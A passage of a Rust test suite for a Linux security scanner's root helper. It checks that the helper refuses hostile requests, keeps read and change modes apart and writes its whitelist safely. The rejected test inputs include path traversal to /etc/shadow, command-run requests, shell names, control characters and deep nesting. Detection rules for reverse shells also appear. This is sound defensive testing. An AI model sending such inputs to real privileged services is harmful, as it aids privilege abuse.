//! The root helper (scanner --scan-helper=read|change): every request is validated before anything
//! is done, each mode accepts only its own requests, and files are written whole, only where they
//! should be.
#![allow(clippy::disallowed_methods)] // tests start programs of their own

use scanner::config::Config;
use scanner::helper::{handle, parse_request, Mode, Places, Request};
use scanner::{ModuleId, ScanOptions, SysRoot};
use std::fs;
use std::path::Path;

/// A test folder that others cannot write to (not under /tmp): the helper writes only where only
/// root can.
fn folder() -> tempfile::TempDir {
    tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir")
}

fn places(dir: &Path) -> Places {
    Places {
        root: SysRoot::new(dir.join("root")),
        whitelist: dir.join("etc/scanner/whitelist.toml"),
        baselines: dir.join("var/lib/scanner"),
        reports: dir.join("var/log/scanner"),
        last_scan: dir.join("var/lib/scanner/last-scan.json"),
        lock_dir: dir.join("run/scanner"),
        journal: false,
    }
}

#[test]
fn anything_but_a_known_request_with_plain_values_is_refused() {
    for bad in [
        r#"{"request":"run-command","command":"id"}"#,
        r#"{"request":"scan","modules":["net_proc"],"extra":1}"#,
        r#"{"request":"scan","modules":"net_proc"}"#,
        r#"{"request":"scan","modules":["no_such_module"]}"#,
        r#"{"request":"scan","modules":[],"tools":[]}"#,
        r#"{"request":"scan","modules":["net_proc"],"tools":["bash"]}"#,
        r#"{"request":"scan","modules":["net_proc"],"baseline":"../../etc/shadow"}"#,
        r#"{"request":"scan","modules":["net_proc"],"baseline":"/var/lib/scanner/x"}"#,
        r#"{"request":"scan","modules":["net_proc"],"baseline":"my baseline"}"#,
        // saving a baseline was removed from the helper: it is refused in any form
        r#"{"request":"save-baseline","name":"after-updates-2"}"#,
        r#"{"request":"save-baseline","name":"after-updates-2","replace":true}"#,
        r#"{"request":"save-baseline","name":"baseline","replace":true}"#,
        r#"{"request":"nightly-report","path":"/etc/shadow"}"#,
        r#"{"request":"hide-rule","rule":"net-revshell"}"#,
        r#"{"request":"hide-rule","rule":"INT-CLOCK","extra":true}"#,
        r#"{"request":"trust-listen-process","name":"../bin/sh"}"#,
        r#"{"request":"trust-listen-process","name":"a b"}"#,
        r#"{"request":"approve-finding","rule":"INT-CLOCK","title":"","severity":"Medium"}"#,
        r#"{"request":"approve-finding","rule":"INT-CLOCK","title":"t","severity":"Huge"}"#,
        r#"{"request":"show-finding","key":"no bar here"}"#,
        r#"{"request":"show-everything","all":true}"#,
        "not json",
        r#"[{"request":"nightly-report"}]"#,
        "",
    ] {
        assert!(parse_request(bad.as_bytes()).is_err(), "accepted: {bad}");
    }
    let many = Request::ApproveFinding {
        rule: "INT-CLOCK".into(),
        title: "t".into(),
        severity: scanner::Severity::Medium,
        subjects: (0..=scanner::helper::MOST_SUBJECTS).map(|i| format!("x{i}")).collect(),
    };
    assert!(parse_request(&serde_json::to_vec(&many).expect("json")).is_err(), "too many subjects");
    // a finding about as many things as a finding keeps can be approved: 0.40.64 took 200 of
    // the 2000 a finding may have, and refused the rest
    let mut big = scanner::Finding::new(scanner::Severity::Medium, "persistence", "INT-CLOCK", "t")
        .about((0..5000).map(|i| format!("/home/anna/.local/share/x/file-{i:05}-{}", "y".repeat(500))));
    // as a report holds it: cut, and summarised past the most
    big.make_visible();
    assert_eq!(big.subjects.len(), 2000);
    let all = Request::ApproveFinding {
        rule: "INT-CLOCK".into(),
        title: "t".into(),
        severity: scanner::Severity::Medium,
        subjects: big.subjects.clone(),
    };
    assert!(parse_request(&serde_json::to_vec(&all).expect("json")).is_ok(), "the subjects of a finding");
    assert!(parse_request(&vec![b' '; 3 * 1024 * 1024]).is_err(), "a request over 2 MiB");
}

#[test]
fn the_requests_the_window_sends_are_taken() {
    for good in [
        r#"{"request":"scan","modules":["net_proc","persistence"],"tools":["debsums"],"deep_pid_scan":true}"#,
        r#"{"request":"scan","modules":["net_proc"],"baseline":"baseline"}"#,
        r#"{"request":"scan","modules":["net_proc"],"baseline":"after-updates"}"#,
        r#"{"request":"nightly-report"}"#,
        r#"{"request":"hide-rule","rule":"INT-CLOCK"}"#,
        r#"{"request":"hide-rule","rule":"NET-REVSHELL","confirm_rule_id":"NET-REVSHELL"}"#,
        r#"{"request":"show-rule","rule":"NET-REVSHELL"}"#,
        r#"{"request":"approve-finding","rule":"NET-LISTEN-UNKNOWN","title":"Unknown listening port tcp/8080 (node)","severity":"High","subjects":["tcp/8080 node"]}"#,
        r#"{"request":"unapprove-finding","rule":"NET-LISTEN-UNKNOWN","title":"Unknown listening port tcp/8080 (node)"}"#,
        r#"{"request":"trust-listen-process","name":"kdeconnectd"}"#,
        r#"{"request":"untrust-listen-process","name":"kdeconnectd"}"#,
        r#"{"request":"show-finding","key":"NET-X|a port"}"#,
        r#"{"request":"show-everything"}"#,
    ] {
        parse_request(good.as_bytes()).unwrap_or_else(|e| panic!("{good}: {e}"));
    }
}

#[test]
fn a_whole_whitelist_is_never_taken() {
    // the request that took the whole file was removed: it is refused in any form
    let text = Config { ignore_rules: vec!["NET-REVSHELL".into()], ..Config::default() }.to_toml().expect("toml");
    for request in [
        serde_json::json!({"request": "save-whitelist", "text": text}),
        serde_json::json!({"request": "hide-rule", "rule": "INT-CLOCK", "text": text}),
        serde_json::json!({"request": "show-everything", "whitelist": text}),
    ] {
        assert!(parse_request(request.to_string().as_bytes()).is_err(), "{request}");
    }
}

#[test]
fn only_rules_that_checks_md_lists_are_taken() {
    for rule in ["NO-SUCH-RULE", "PERS-CRON-NOPE", "CFG-WHITELIST-CHANGED", "CFG-BASELINE-CHANGED"] {
        let request = Request::HideRule { rule: rule.into(), confirm_rule_id: Some(rule.into()) };
        assert!(parse_request(&serde_json::to_vec(&request).expect("json")).is_err(), "{rule}");
        let approve = Request::ApproveFinding {
            rule: rule.into(),
            title: "t".into(),
            severity: scanner::Severity::Low,
            subjects: vec![],
        };
        assert!(parse_request(&serde_json::to_vec(&approve).expect("json")).is_err(), "{rule}");
    }
    // ids, suffixes (INT-JOURNAL-CORRUPT / -VOLATILE) and prefixes (PERS-SSHD-*) of the tables
    for rule in [
        "INT-CLOCK",
        "INT-JOURNAL-VOLATILE",
        "PERS-SSH-ENV",
        "PERS-SSHD-ROOTLOGIN",
        "BASE-BOOT-ENTRY-CHANGED",
        "KERN-EBPF-PINNED",
    ] {
        assert!(scanner::rules::known(rule), "{rule}");
    }
    // an id that only starts like a registered one, or is spelt a little differently, is no rule
    for rule in ["PERS-SSHD-ROOT-LOGIN", "PERS-SSHD-", "PERS-SSHD-ANYTHING", "NET-REVSHEL", "INT-CLOCK-X"] {
        assert!(!scanner::rules::known(rule), "{rule}");
        let hide = Request::HideRule { rule: rule.into(), confirm_rule_id: Some(rule.into()) };
        assert!(
            parse_request(&serde_json::to_vec(&hide).expect("json")).is_err(),
            "{rule} can be hidden from the window"
        );
    }
    assert!(!scanner::rules::can_be_serious("INT-CLOCK"));
    assert!(scanner::rules::can_be_serious("NET-REVSHELL"));
    assert!(scanner::rules::can_be_serious("NET-LISTEN-UNKNOWN"), "High–Info can be High");
}

#[test]
fn hiding_a_rule_that_can_be_high_needs_its_id_typed() {
    let dir = folder();
    let places = places(dir.path());
    for confirm in [None, Some("NET-REVSHEL"), Some("net-revshell"), Some("INT-CLOCK")] {
        let request = Request::HideRule { rule: "NET-REVSHELL".into(), confirm_rule_id: confirm.map(Into::into) };
        let reply = handle(&request, Mode::Change, Some(1000), &places);
        assert!(!reply.ok, "{confirm:?}");
        assert!(reply.error.as_deref().unwrap_or("").contains("confirm_rule_id"), "{:?}", reply.error);
    }
    assert!(!places.whitelist.exists(), "nothing written");
    let reply = handle(
        &Request::HideRule { rule: "NET-REVSHELL".into(), confirm_rule_id: Some("NET-REVSHELL".into()) },
        Mode::Change,
        Some(1000),
        &places,
    );
    assert!(reply.ok, "{:?}", reply.error);
    // a rule that is at most Medium needs no confirmation
    assert!(
        handle(
            &Request::HideRule { rule: "INT-CLOCK".into(), confirm_rule_id: None },
            Mode::Change,
            Some(1000),
            &places
        )
        .ok
    );
    assert_eq!(Config::load(&places.whitelist).expect("load").ignore_rules, ["NET-REVSHELL", "INT-CLOCK"]);
}

#[test]
fn a_request_in_the_wrong_mode_is_refused_and_nothing_is_done() {
    let dir = folder();
    let places = places(dir.path());
    // the reading helper changes nothing
    for request in [Request::HideRule { rule: "INT-CLOCK".into(), confirm_rule_id: None }, Request::ShowEverything {}] {
        let reply = handle(&request, Mode::Read, Some(1000), &places);
        assert!(!reply.ok, "{request:?}");
        assert!(reply.error.as_deref().unwrap_or("").contains("change helper"), "{:?}", reply.error);
        assert!(reply.logged.as_deref().unwrap_or("").contains("refused"));
    }
    assert!(!places.whitelist.exists() && !places.saved().exists());
    // and the change helper does not read
    for request in [
        Request::NightlyReport {},
        Request::Scan { modules: vec!["persistence".into()], tools: vec![], deep_pid_scan: false, baseline: None },
    ] {
        let reply = handle(&request, Mode::Change, Some(1000), &places);
        assert!(!reply.ok && reply.report.is_none(), "{request:?}");
    }
    assert_eq!(Mode::parse("read"), Some(Mode::Read));
    assert_eq!(Mode::parse("change"), Some(Mode::Change));
    assert_eq!(Mode::parse("all"), None);
}

#[test]
fn each_change_is_one_entry_made_to_the_whitelist_as_it_is_logged_with_a_backup() {
    let dir = folder();
    let places = places(dir.path());
    // existing whitelist entries stay: the helper reads the file, the window never sends it
    fs::create_dir_all(places.whitelist.parent().expect("folder")).expect("mkdir");
    let mine = Config { ignore_evidence_containing: vec!["my own note".into()], ..Config::default() };
    fs::write(&places.whitelist, mine.to_toml().expect("toml")).expect("write");

    let hide = handle(
        &Request::HideRule { rule: "INT-CLOCK".into(), confirm_rule_id: None },
        Mode::Change,
        Some(1001),
        &places,
    );
    assert!(hide.ok, "{:?}", hide.error);
    let log = hide.logged.expect("logged");
    assert!(log.starts_with("request=hide-rule mode=change caller_uid=1001 done"), "{log}");
    assert!(log.contains("hidden now: ignore_rules: INT-CLOCK; shown again: nothing"), "{log}");

    let finding = Request::ApproveFinding {
        rule: "NET-LISTEN-UNKNOWN".into(),
        title: "Unknown listening port tcp/8080 (node)".into(),
        severity: scanner::Severity::High,
        subjects: vec!["tcp/8080 node".into()],
    };
    // approved only because root's own report holds it
    keep_report(
        &places,
        vec![
            found(
                "NET-LISTEN-UNKNOWN",
                "Unknown listening port tcp/8080 (node)",
                scanner::Severity::High,
                &["tcp/8080 node"],
            ),
            found(
                "NET-LISTEN-UNKNOWN",
                "Unknown listening port tcp/9000 (my-dev-server)",
                scanner::Severity::Medium,
                &["tcp/9000 my-dev-server"],
            )
            .program("my-dev-server", Some("/usr/bin/my-dev-server")),
        ],
    );
    assert!(handle(&finding, Mode::Change, Some(1001), &places).ok);
    assert!(
        handle(&Request::TrustListenProcess { name: "my-dev-server".into() }, Mode::Change, Some(1001), &places).ok
    );
    let cfg = Config::load(&places.whitelist).expect("load");
    assert_eq!(cfg.ignore_rules, ["INT-CLOCK"]);
    assert_eq!(cfg.ignore_evidence_containing, ["my own note"]);
    assert_eq!(cfg.approved_findings.len(), 1);
    assert_eq!(cfg.approved_findings[0].severity, Some(scanner::Severity::High));
    assert!(cfg.trusted_by_you().contains(&"my-dev-server".to_string()));

    // and each one is shown again on its own
    assert!(handle(&Request::ShowRule { rule: "INT-CLOCK".into() }, Mode::Change, None, &places).ok);
    assert!(
        handle(
            &Request::UnapproveFinding {
                rule: "NET-LISTEN-UNKNOWN".into(),
                title: "Unknown listening port tcp/8080 (node)".into()
            },
            Mode::Change,
            None,
            &places
        )
        .ok
    );
    let cfg = Config::load(&places.whitelist).expect("load");
    assert!(cfg.ignore_rules.is_empty() && cfg.approved_findings.is_empty());
    assert!(cfg.trusted_by_you().contains(&"my-dev-server".to_string()));
    assert!(handle(&Request::ShowEverything {}, Mode::Change, None, &places).ok);
    let cfg = Config::load(&places.whitelist).expect("load");
    assert!(cfg.trusted_by_you().is_empty());
    assert_eq!(cfg.ignore_evidence_containing, ["my own note"], "not a hiding of the window's");

    assert!(places.whitelist.with_extension("toml.bak").exists());
    use std::os::unix::fs::PermissionsExt;
    assert_eq!(fs::metadata(&places.whitelist).expect("meta").permissions().mode() & 0o777, 0o644);
    assert!(!places.whitelist.with_extension("toml.new").exists());
}

#[test]
fn a_scan_compares_with_a_saved_baseline_or_the_automatic_one_and_saves_neither() {
    let dir = folder();
    let places = places(dir.path());
    fs::create_dir_all(places.root.root()).expect("root");
    let scan = |baseline: Option<&str>| Request::Scan {
        modules: vec!["persistence".into()],
        tools: vec![],
        deep_pid_scan: false,
        baseline: baseline.map(Into::into),
    };
    assert!(!handle(&scan(Some("nope")), Mode::Read, None, &places).ok, "a saved baseline that is not there");
    assert!(!handle(&scan(Some("baseline")), Mode::Read, None, &places).ok, "no automatic baseline yet");
    // a baseline saved as root in a terminal, in the folder of saved baselines
    let report = scanner::run_scan(
        &places.root,
        &Config::default(),
        &ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() },
        &|_| {},
    );
    fs::create_dir_all(places.saved()).expect("saved");
    scanner::baseline::Baseline::from_report(&report).save(&places.saved().join("mine.json")).expect("save");
    let compared = handle(&scan(Some("mine")), Mode::Read, None, &places);
    assert!(compared.ok, "{:?}", compared.error);
    assert!(compared.report.expect("report").baseline_compared.is_some());
    // a scan from the window never saves the automatic baseline (the nightly scan does)
    assert!(handle(&scan(None), Mode::Read, None, &places).ok);
    assert!(!places.automatic_baseline().exists());
}

#[test]
fn the_nightly_report_comes_from_roots_folder() {
    let dir = folder();
    let places = places(dir.path());
    assert!(!handle(&Request::NightlyReport {}, Mode::Read, None, &places).ok, "no report yet");
    fs::create_dir_all(&places.reports).expect("mkdir");
    let report = scanner::report::Report { hostname: "h".into(), ..Default::default() };
    fs::write(places.reports.join("report-20261204-0312.json"), serde_json::to_string(&report).expect("json"))
        .expect("write");
    let reply = handle(&Request::NightlyReport {}, Mode::Read, Some(1000), &places);
    assert!(reply.ok, "{:?}", reply.error);
    assert_eq!(reply.report.expect("report").hostname, "h");
    assert!(reply.logged.expect("logged").starts_with("request=nightly-report mode=read caller_uid=1000 done"));
}

#[test]
fn the_helper_mode_takes_one_fixed_word_and_runs_only_as_root() {
    let exe = env!("CARGO_BIN_EXE_scanner");
    for words in [
        &["--scan-helper"][..],
        &["--scan-helper=all"],
        &["--scan-helper=read", "--root", "/tmp"],
        &["--scan-helper", "read"],
    ] {
        let out = std::process::Command::new(exe).args(words).output().expect("run");
        assert_eq!(out.status.code(), Some(3), "{words:?}");
    }
    if !rustix::process::getuid().is_root() {
        let mut child = std::process::Command::new(exe)
            .arg("--scan-helper=read")
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .expect("run");
        use std::io::Write;
        child.stdin.take().expect("stdin").write_all(br#"{"request":"nightly-report"}"#).expect("write");
        let out = child.wait_with_output().expect("wait");
        assert_eq!(out.status.code(), Some(1));
        assert!(String::from_utf8_lossy(&out.stdout).contains("only as root"));
    }
}

#[test]
fn the_package_has_two_actions_each_asking_every_time() {
    let policy = fs::read_to_string("packaging/deb/org.scanner.helper.policy").expect("policy");
    assert!(!policy.contains("auth_admin_keep"), "no password may be kept");
    assert_eq!(policy.matches("<action id=").count(), 2);
    assert_eq!(policy.matches("<allow_active>auth_admin</allow_active>").count(), 2);
    assert_eq!(policy.matches("<allow_any>no</allow_any>").count(), 2);
    assert_eq!(policy.matches("<allow_inactive>no</allow_inactive>").count(), 2);
    assert!(
        policy.contains("<message>Change what the scanner hides, also in the nightly check."),
        "the change is named in the dialog"
    );
    assert!(policy.contains("$(command_line)"), "the dialog shows what is asked for");
    // the helper no longer saves baselines, and the dialog does not suggest it might
    assert!(!policy.contains("baseline") && !policy.contains("compares with"));
    let change = fs::read_to_string("packaging/deb/scan-helper-change").expect("wrapper");
    assert!(!change.contains("baseline"));
    let build = fs::read_to_string("scripts/build-deb.sh").expect("build");
    for mode in [Mode::Read, Mode::Change] {
        assert!(policy.contains(&format!(r#"<action id="{}">"#, mode.action())));
        assert!(policy.contains(&format!(
            r#"<annotate key="org.freedesktop.policykit.exec.path">{}</annotate>"#,
            mode.wrapper()
        )));
        let name = mode.wrapper().rsplit('/').next().expect("name");
        let wrapper = fs::read_to_string(format!("packaging/deb/{name}")).expect("wrapper");
        let run: Vec<&str> = wrapper.lines().filter(|l| !l.starts_with('#') && !l.trim().is_empty()).collect();
        // a look takes no argument; a change takes one, what the dialog showed, which the helper checks
        let expected = match mode {
            Mode::Read => "exec /usr/bin/scanner --scan-helper=read".to_string(),
            Mode::Change => "exec /usr/bin/scanner --scan-helper=change \"--described=$1\"".to_string(),
        };
        assert_eq!(run, [expected], "the wrapper passes nothing of the caller on but the text of the dialog");
        assert!(build.contains(&format!("\"$PKG{}\"", mode.wrapper())));
    }
}

/// Every rule id written in the scanner's source is listed in docs/CHECKS.md, so that the window can
/// hide (and the helper accept) any rule the scanner reports.
#[test]
fn every_rule_in_the_source_is_listed_in_checks_md() {
    fn files(dir: &Path, out: &mut Vec<std::path::PathBuf>) {
        for entry in fs::read_dir(dir).expect("read") {
            let path = entry.expect("entry").path();
            if path.is_dir() {
                files(&path, out);
            } else if path.extension().is_some_and(|e| e == "rs") {
                out.push(path);
            }
        }
    }
    let mut all = Vec::new();
    files(Path::new("src"), &mut all);
    let prefixes =
        ["PERS", "NET", "PROC", "FS", "BASE", "KERN", "DESK", "AUTH", "INT", "UPD", "SVC", "EXT", "CFG", "CORR"];
    let mut missing = std::collections::BTreeSet::new();
    for path in all {
        let text = fs::read_to_string(&path).expect("read");
        for piece in text.split('"').skip(1).step_by(2) {
            let shaped = piece.len() > 4
                && !piece.ends_with('-')
                && piece.bytes().all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'-')
                && prefixes.iter().any(|p| piece.strip_prefix(p).is_some_and(|rest| rest.starts_with('-')));
            // "RULE-ORDINARY" is a key of src/context.rs for a rule's ordinary form, not a rule
            if shaped && !piece.ends_with("-ORDINARY") && !scanner::rules::known(piece) {
                missing.insert(format!("{piece} ({})", path.display()));
            }
        }
    }
    assert!(missing.is_empty(), "rules not in docs/CHECKS.md:\n{}", missing.into_iter().collect::<Vec<_>>().join("\n"));
}

/// Every file under a folder with its content, to see that nothing was written.
fn contents(dir: &Path) -> Vec<(std::path::PathBuf, Vec<u8>)> {
    fn walk(dir: &Path, out: &mut Vec<(std::path::PathBuf, Vec<u8>)>) {
        for entry in fs::read_dir(dir).into_iter().flatten().flatten() {
            let path = entry.path();
            if path.is_dir() {
                walk(&path, out);
            } else {
                out.push((path.clone(), fs::read(&path).unwrap_or_default()));
            }
        }
    }
    let mut out = Vec::new();
    walk(dir, &mut out);
    out.sort();
    out
}

#[test]
fn the_read_helper_writes_nothing() {
    let dir = folder();
    let places = places(dir.path());
    fs::create_dir_all(places.root.root()).expect("root");
    fs::create_dir_all(places.whitelist.parent().expect("folder")).expect("mkdir");
    fs::write(&places.whitelist, Config::default().to_toml().expect("toml")).expect("write");
    let before = contents(dir.path());
    let scan = Request::Scan {
        modules: vec!["persistence".into(), "fs_perms".into()],
        tools: vec![],
        deep_pid_scan: false,
        baseline: None,
    };
    assert!(handle(&scan, Mode::Read, Some(1000), &places).ok);
    let _ = handle(&Request::NightlyReport {}, Mode::Read, Some(1000), &places);
    // every change request, refused by the read helper
    for change in [
        Request::HideRule { rule: "INT-CLOCK".into(), confirm_rule_id: None },
        Request::ShowRule { rule: "INT-CLOCK".into() },
        Request::TrustListenProcess { name: "node".into() },
        Request::UntrustListenProcess { name: "node".into() },
        Request::ShowFinding { key: "INT-CLOCK|t".into() },
        Request::ShowEverything {},
        Request::UnapproveFinding { rule: "INT-CLOCK".into(), title: "t".into() },
        Request::ApproveFinding {
            rule: "INT-CLOCK".into(),
            title: "t".into(),
            severity: scanner::Severity::Medium,
            subjects: vec![],
        },
    ] {
        assert!(!handle(&change, Mode::Read, Some(1000), &places).ok, "{change:?}");
    }
    // the scan kept its report for checking approvals against, and nothing else was written
    let after = contents(dir.path());
    let changed: Vec<_> = after.iter().filter(|entry| !before.contains(entry)).map(|(path, _)| path.clone()).collect();
    assert_eq!(changed, std::slice::from_ref(&places.last_scan), "the read helper wrote more than its report");
    assert!(before.iter().all(|entry| after.contains(entry)), "the read helper changed a file");
}

#[test]
fn manipulated_requests_are_always_refused() {
    let valid = r#"{"request":"hide-rule","rule":"INT-CLOCK"}"#;
    assert!(parse_request(valid.as_bytes()).is_ok());
    for bad in [
        // two requests at once, or one followed by more
        format!("{valid}{valid}"),
        format!("{valid}\n{{\"request\":\"show-everything\"}}"),
        format!("{valid} trailing"),
        // the field twice, the tag twice, the tag missing or of another type
        r#"{"request":"hide-rule","rule":"INT-CLOCK","rule":"NET-REVSHELL"}"#.into(),
        r#"{"request":"hide-rule","request":"show-everything","rule":"INT-CLOCK"}"#.into(),
        r#"{"rule":"INT-CLOCK"}"#.into(),
        r#"{"request":1,"rule":"INT-CLOCK"}"#.into(),
        r#"{"request":"HIDE-RULE","rule":"INT-CLOCK"}"#.into(),
        // a rule id in another form
        r#"{"request":"hide-rule","rule":"INT-CLOCK\u0000"}"#.into(),
        r#"{"request":"hide-rule","rule":" INT-CLOCK"}"#.into(),
        r#"{"request":"hide-rule","rule":["INT-CLOCK"]}"#.into(),
        // the rules that report changes to the whitelist cannot be hidden by any request
        r#"{"request":"hide-rule","rule":"CFG-WHITELIST-CHANGED","confirm_rule_id":"CFG-WHITELIST-CHANGED"}"#.into(),
        r#"{"request":"approve-finding","rule":"CFG-WHITELIST-CHANGED","title":"t","severity":"High"}"#.into(),
        // control characters
        "{\"request\":\"show-finding\",\"key\":\"INT-CLOCK|t\\u001b[2J\"}".into(),
        r#"{"request":"trust-listen-process","name":"node\n"}"#.into(),
        // nesting deep enough to exhaust a careless parser
        format!("{}{}", "[".repeat(10_000), "]".repeat(10_000)),
    ] {
        assert!(parse_request(bad.as_bytes()).is_err(), "accepted: {bad:.200}");
    }
    assert!(parse_request(&[0xff, 0xfe, b'{', b'}']).is_err(), "not UTF-8");
}

fn hide(rule: &str) -> Request {
    Request::HideRule { rule: rule.into(), confirm_rule_id: None }
}

#[test]
fn changes_made_at_the_same_time_are_all_kept() {
    let dir = folder();
    let places = places(dir.path());
    let rules: Vec<String> = scanner::rules::all()
        .iter()
        .map(|r| r.id.to_string())
        .filter(|id| scanner::rules::can_be_hidden(id) && !scanner::rules::can_be_serious(id))
        .take(12)
        .collect();
    assert_eq!(rules.len(), 12);
    std::thread::scope(|scope| {
        for rule in &rules {
            let places = &places;
            scope.spawn(move || assert!(handle(&hide(rule), Mode::Change, Some(1000), places).ok));
        }
    });
    let cfg = Config::load(&places.whitelist).expect("load");
    let mut hidden = cfg.ignore_rules.clone();
    hidden.sort();
    let mut wanted = rules.clone();
    wanted.sort();
    assert_eq!(hidden, wanted, "a change was lost");
}

#[test]
fn a_change_that_cannot_be_finished_leaves_the_whitelist_as_it_was() {
    let dir = folder();
    let places = places(dir.path());
    assert!(handle(&hide("INT-CLOCK"), Mode::Change, None, &places).ok);
    let before = fs::read(&places.whitelist).expect("read");
    // leftovers of an interrupted run are replaced
    fs::write(places.whitelist.with_extension("toml.new"), "half a file").expect("write");
    let record = scanner::config_update::record_path(&places.whitelist);
    // the temporary file of `saving::atomic_write` is named after the file and this process
    let leftover = record.with_file_name(format!(
        ".{}.new-{}",
        record.file_name().expect("name").to_string_lossy(),
        std::process::id()
    ));
    fs::write(&leftover, "half").expect("write");
    // the record cannot be written: a folder is in its place
    let kept = record.with_extension("kept");
    fs::rename(&record, &kept).expect("move");
    fs::create_dir(&record).expect("mkdir");
    let reply = handle(&hide("INT-WTMP"), Mode::Change, None, &places);
    let why = reply.error.clone().unwrap_or_default();
    assert!(!reply.ok && why.contains("was not changed"), "{why}");
    assert_eq!(fs::read(&places.whitelist).expect("read"), before, "the whitelist changed after all");
    assert!(!places.whitelist.with_extension("toml.new").exists(), "the new file was left behind");
    // with the record back, the same change goes through, and nothing is left over
    fs::remove_dir(&record).expect("rmdir");
    fs::rename(&kept, &record).expect("move");
    assert!(handle(&hide("INT-WTMP"), Mode::Change, None, &places).ok);
    let cfg = Config::load(&places.whitelist).expect("load");
    assert!(cfg.ignore_rules.contains(&"INT-WTMP".to_string()));
    assert_eq!(fs::read(places.whitelist.with_extension("toml.bak")).expect("backup"), before);
    assert!(!places.whitelist.with_extension("toml.new").exists() && !leftover.exists());
}

#[test]
fn the_helper_files_are_installed_for_root_only() {
    let build = fs::read_to_string("scripts/build-deb.sh").expect("build");
    for mode in [Mode::Read, Mode::Change] {
        let line = format!("\"$PKG{}\"", mode.wrapper());
        let install = build.lines().find(|l| l.contains(&line)).expect("installed");
        assert!(install.contains("install -D -m 0755 "), "{install}");
    }
    let policy = build.lines().find(|l| l.contains("org.scanner.helper.policy\"")).expect("policy");
    assert!(policy.contains("install -D -m 0644 "), "{policy}");
    // the package's files belong to root: dpkg-deb builds with --root-owner-group
    assert!(build.contains("dpkg-deb --root-owner-group"), "the package must not carry the builder's user id");
    // and the window uses them only when root alone can change them
    let helper = fs::read_to_string("src/helper/window.rs").expect("source");
    assert!(helper.contains("crate::trust::changeable_by_others(Path::new(p)).is_none()"));
}

/// A finding as a scan makes it.
fn found(rule: &str, title: &str, severity: scanner::Severity, subjects: &[&str]) -> scanner::finding::Finding {
    scanner::finding::Finding::new(severity, "test", rule, title).about(subjects.iter().map(|s| s.to_string()))
}

/// Keep a report as root's last scan through the helper, made now.
fn keep_report(places: &Places, findings: Vec<scanner::finding::Finding>) {
    let report = scanner::report::Report {
        generated_at: scanner::clock::local(scanner::clock::now(), scanner::clock::STAMP),
        findings,
        ..scanner::report::Report::default()
    };
    fs::create_dir_all(places.last_scan.parent().expect("folder")).expect("mkdir");
    fs::write(&places.last_scan, serde_json::to_vec(&report).expect("json")).expect("write");
}

fn approve(rule: &str, title: &str, severity: scanner::Severity, subjects: &[&str]) -> Request {
    Request::ApproveFinding {
        rule: rule.into(),
        title: title.into(),
        severity,
        subjects: subjects.iter().map(|s| s.to_string()).collect(),
    }
}

#[test]
fn only_a_finding_that_roots_own_report_holds_can_be_approved() {
    use scanner::Severity::{Critical, High, Medium};
    let dir = folder();
    let places = places(dir.path());
    let evil = approve("PERS-CRON-CMD", "Suspicious cron job", Critical, &["/etc/cron.d/evil"]);
    // no report at all: refused, and the whitelist is not even created
    let reply = handle(&evil, Mode::Change, Some(1000), &places);
    assert!(
        !reply.ok && reply.error.as_deref().unwrap_or("").contains("no report that root wrote"),
        "{:?}",
        reply.error
    );
    assert!(!places.whitelist.exists());
    // a report that holds a different thing: refused, in advance of a finding that was never found
    keep_report(&places, vec![found("PERS-CRON-CMD", "Suspicious cron job", Critical, &["/etc/cron.d/known"])]);
    let reply = handle(&evil, Mode::Change, Some(1000), &places);
    assert!(
        !reply.ok && reply.error.as_deref().unwrap_or("").contains("not in the last scan as administrator"),
        "{:?}",
        reply.error
    );
    assert!(!places.whitelist.exists(), "nothing was written");
    // each part of the finding has to match: rule, title, level and the subjects as a whole
    keep_report(
        &places,
        vec![found("PERS-CRON-CMD", "Suspicious cron job", Critical, &["/etc/cron.d/evil", "/etc/cron.d/other"])],
    );
    for wrong in [
        approve("PERS-CRON-UNKNOWN", "Suspicious cron job", Critical, &["/etc/cron.d/evil", "/etc/cron.d/other"]),
        approve("PERS-CRON-CMD", "Another title", Critical, &["/etc/cron.d/evil", "/etc/cron.d/other"]),
        approve("PERS-CRON-CMD", "Suspicious cron job", High, &["/etc/cron.d/evil", "/etc/cron.d/other"]),
        approve("PERS-CRON-CMD", "Suspicious cron job", Critical, &["/etc/cron.d/evil"]),
        approve(
            "PERS-CRON-CMD",
            "Suspicious cron job",
            Critical,
            &["/etc/cron.d/evil", "/etc/cron.d/other", "/etc/cron.d/more"],
        ),
        approve("PERS-CRON-CMD", "Suspicious cron job", Critical, &[]),
    ] {
        assert!(!handle(&wrong, Mode::Change, Some(1000), &places).ok, "{wrong:?}");
    }
    assert!(!places.whitelist.exists());
    // the same subjects in another order, or one of them twice, is another way to write the same request:
    // only the report's own goes through
    for wrong in [
        &["/etc/cron.d/other", "/etc/cron.d/evil"][..],
        &["/etc/cron.d/evil", "/etc/cron.d/evil", "/etc/cron.d/other"],
        &["/etc/cron.d/evil", "/etc/cron.d/other", "/etc/cron.d/evil"],
    ] {
        let wrong = approve("PERS-CRON-CMD", "Suspicious cron job", Critical, wrong);
        assert!(!handle(&wrong, Mode::Change, Some(1000), &places).ok, "{wrong:?}");
    }
    assert!(!places.whitelist.exists());
    let right = approve("PERS-CRON-CMD", "Suspicious cron job", Critical, &["/etc/cron.d/evil", "/etc/cron.d/other"]);
    assert!(handle(&right, Mode::Change, Some(1000), &places).ok);
    assert_eq!(Config::load(&places.whitelist).expect("load").approved_findings.len(), 1);
    // a finding with no subjects is approved by its title, and a High one is not a Medium one
    keep_report(&places, vec![found("INT-CLOCK", "The clock is not synchronised right now", Medium, &[])]);
    assert!(
        handle(
            &approve("INT-CLOCK", "The clock is not synchronised right now", Medium, &[]),
            Mode::Change,
            None,
            &places
        )
        .ok
    );
    assert!(
        !handle(
            &approve("INT-CLOCK", "The clock is not synchronised right now", Critical, &[]),
            Mode::Change,
            None,
            &places
        )
        .ok
    );
}

#[test]
fn the_last_nightly_report_vouches_for_a_finding_too_and_an_old_report_does_not() {
    use scanner::Severity::High;
    let dir = folder();
    let places = places(dir.path());
    let request = approve("NET-LISTEN-UNKNOWN", "Unknown listening port tcp/9999 (nc)", High, &["tcp/9999 nc"]);
    let report = |generated_at: String| scanner::report::Report {
        generated_at,
        findings: vec![found("NET-LISTEN-UNKNOWN", "Unknown listening port tcp/9999 (nc)", High, &["tcp/9999 nc"])],
        ..scanner::report::Report::default()
    };
    // an old report: refused
    let old =
